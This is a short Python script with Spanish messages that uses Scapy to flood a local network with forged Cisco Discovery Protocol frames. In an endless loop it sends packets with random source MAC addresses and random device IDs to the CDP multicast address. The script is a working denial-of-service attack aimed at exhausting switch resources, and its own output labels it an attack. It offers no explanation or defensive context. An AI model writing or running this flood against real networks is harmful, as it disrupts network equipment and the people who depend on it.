##SCRIPT DE SCAPY
from scapy.all import *
load_contrib("cdp") 

m = "01:00:0c:cc:cc:cc"

print("[*] Iniciando inundación de CDP... Presiona Ctrl+C para detener.")

try:
    while True:

        p = Ether(src=RandMAC(), dst=m)/LLC()/SNAP()/CDPv2_HDR(msg=[CDPMsgDeviceID(val=RandString(8))])
        
        sendp(p, iface="eth0", verbose=0)

except KeyboardInterrupt:
    print("\n[*] Ataque detenido por el usuario. Limpiando recursos...")
